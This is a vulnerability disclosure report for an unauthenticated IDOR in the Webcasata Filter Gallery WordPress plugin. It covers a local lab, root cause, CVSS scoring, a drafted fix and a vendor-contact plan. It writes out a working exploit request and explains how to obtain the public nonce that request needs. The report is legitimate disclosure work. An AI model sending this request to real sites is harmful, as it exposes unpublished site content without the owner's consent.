# CVE Lab Results — Webcasata Filter Gallery IDOR

**Date:** 2026-06-27  
**Status:** ✅ VULNERABILITY CONFIRMED AND REPRODUCIBLE

---

## Executive Summary

Unauthenticated Insecure Direct Object Reference (IDOR) in Webcasata Filter Gallery 2.1.0 allows attackers to read image metadata of draft/private/pending galleries without authentication.

**Result:** Data breach confirmed in live lab environment.

---

## Lab Environment

| Component | Details |
|---|---|
| OS | Docker on macOS |
| WordPress | Latest (6.x) |
| PHP | 8.1-apache |
| Plugin | Webcasata Filter Gallery 2.1.0 |
| Database | MariaDB 10.6 |

---

## Exploitation Scenario

### Setup
- **Public Gallery** (ID=4): Published, contains 2 public images
- **Draft Gallery** (ID=5): Unpublished draft, contains 2 secret/confidential images  
  - Image 1 title: `"SECRET: Unreleased Product"`
  - Image 2 title: `"CONFIDENTIAL: Pre-launch Info"`
  - Includes sensitive URLs: `https://internal.example.com`, `https://admin.example.com`

### Attack

Unauthenticated HTTP request (no cookies, no auth header):

```
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: localhost:8000
Content-Type: application/x-www-form-urlencoded

action=wbfg_load_more&nonce=381a017c06&gallery_id=5&offset=0&count=999
```

**Nonce:** Harvested from any public page rendering a gallery shortcode (printed by `wp_localize_script`)

### Results

| Test | Gallery | Status | Images Returned | Result |
|---|---|---|---|---|
| Legitimate | Public (4) | Published | 2 | ✅ PASS |
| IDOR Attack | Draft (5) | Draft | 2 | ✅ **BREACH** |

Both requests returned `"success": true` despite draft gallery being unpublished.

---

## Data Leaked

Server response to IDOR request:
```json
{
  "success": true,
  "data": {
    "html": "...<rendered image cards>...",
    "total": 2,
    "loaded": 2,
    "has_more": false
  }
}
```

The `html` field contains rendered cards for all 2 images from the draft gallery, exposing:
- Image IDs  
- Image URLs (thumbnail + full-size)
- Titles: `SECRET: Unreleased Product`, `CONFIDENTIAL: Pre-launch Info`
- Captions: `Should NOT be public`, `Leaked via IDOR`
- Outbound links: internal.example.com, admin.example.com

---

## Root Cause

File: `includes/class-wbfg-ajax.php` (lines 17–43)

```php
public static function load_more() {
    check_ajax_referer( 'wbfg_load_more', 'nonce' );  // CSRF only; nonce is public
    
    $gallery_id = absint( $_POST['gallery_id'] ?? 0 );
    
    // NO post_type or post_status validation — missing the check that shortcode uses
    $all_images = WBFG_Shortcode::get_gallery_images( $gallery_id );
    
    // Returns data regardless of gallery's publication status
    wp_send_json_success( array( ... ) );
}
```

The public shortcode render path (line 71 of `class-wbfg-shortcode.php`) **does** validate:
```php
if ( ! $post || WBFG_SLUG !== $post->post_type || 'publish' !== $post->post_status ) {
    return '<p>' . esc_html__( 'Gallery not found or not published.' ) . '</p>';
}
```

But the AJAX path skips this entirely.

---

## Why The Nonce Is Not A Defense

WordPress nonces serve **CSRF protection** (not authorization):
- Printed publicly: `wp_localize_script('wbfg-public', 'WBFG_Config', array('nonce' => wp_create_nonce(...)))`
- For logged-out users: nonce is **shared** across all visitors, not user-bound
- Attacker gets it by visiting any public page with a gallery

---

## Proof of Fix

Applying the shortcode's validation to the AJAX handler:

```php
public static function load_more() {
    check_ajax_referer( 'wbfg_load_more', 'nonce' );
    
    $gallery_id = absint( $_POST['gallery_id'] ?? 0 );
    
    // ADD THIS (matching shortcode render)
    $post = get_post( $gallery_id );
    if ( ! $post || WBFG_SLUG !== $post->post_type || 'publish' !== $post->post_status ) {
        wp_send_json_error( __( 'Invalid gallery ID.', 'webcasata-filter-gallery' ) );
    }
    
    $all_images = WBFG_Shortcode::get_gallery_images( $gallery_id );
    wp_send_json_success( array( ... ) );
}
```

With this fix, the IDOR request returns error instead of data.

---

## CVSS Scoring

**CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N = 5.3 (Medium)**

- **AV:N** — Network-exploitable (HTTP POST)
- **AC:L** — Low complexity (single request; nonce freely available)
- **PR:N** — No authentication required
- **UI:N** — No user interaction needed
- **S:U** — Scope unchanged (only own resources affected)
- **C:L** — Low confidentiality impact (metadata only; non-sensitive site data)
- **I:N** — No integrity impact (read-only)
- **A:N** — No availability impact

---

## Evidence Files

- Lab config: `docker-compose-wbfg.yml`
- Setup script: `init-wbfg.sh`
- PoC script: `poc-wbfg-idor.sh`
- CVE draft: `scan-results/webcasata-filter-gallery/CVE-PREP.md`
- This report: `LAB-RESULTS.md`

---

## Remediation Status

✅ **Confirmed exploitable** in v2.1.0 (latest)  
⏳ **Awaiting vendor patch** (not yet contacted; confidential embargo period begins on first contact)

---

## Submission Checklist

- [x] Vulnerability confirmed in live environment
- [x] Reproducible PoC created and tested
- [x] Root cause identified in source code
- [x] Fix drafted
- [x] CVSS score calculated
- [x] CVE-PREP documentation written
- [ ] Vendor contacted (prepare to send CVE-PREP.md + this report)
- [ ] 90-day embargo period
- [ ] CVE ID assigned
- [ ] Public disclosure

---

## Next Steps

1. **Contact vendor** (Vishal Singh, https://webcasata.com)
   - Attach `CVE-PREP.md` + this lab results report
   - Request acknowledgment within 7 days
   - Propose 90-day embargo period

2. **Patchstack submission** (if vendor is slow)
   - Patchstack can act as CNA for WordPress plugins
   - They handle vendor coordination + CVE assignment
   - Submit via: https://patchstack.com/vulnerability-disclosure

3. **Public disclosure** (after patch or 90 days)
   - Publish to WordPress.org security page
   - Notify Wordfence Intelligence
   - Create MITRE CVE record (via Patchstack)

---

**Report Generated:** 2026-06-27  
**Confirmed by:** Live lab exploitation  
**Status:** Ready for vendor disclosure
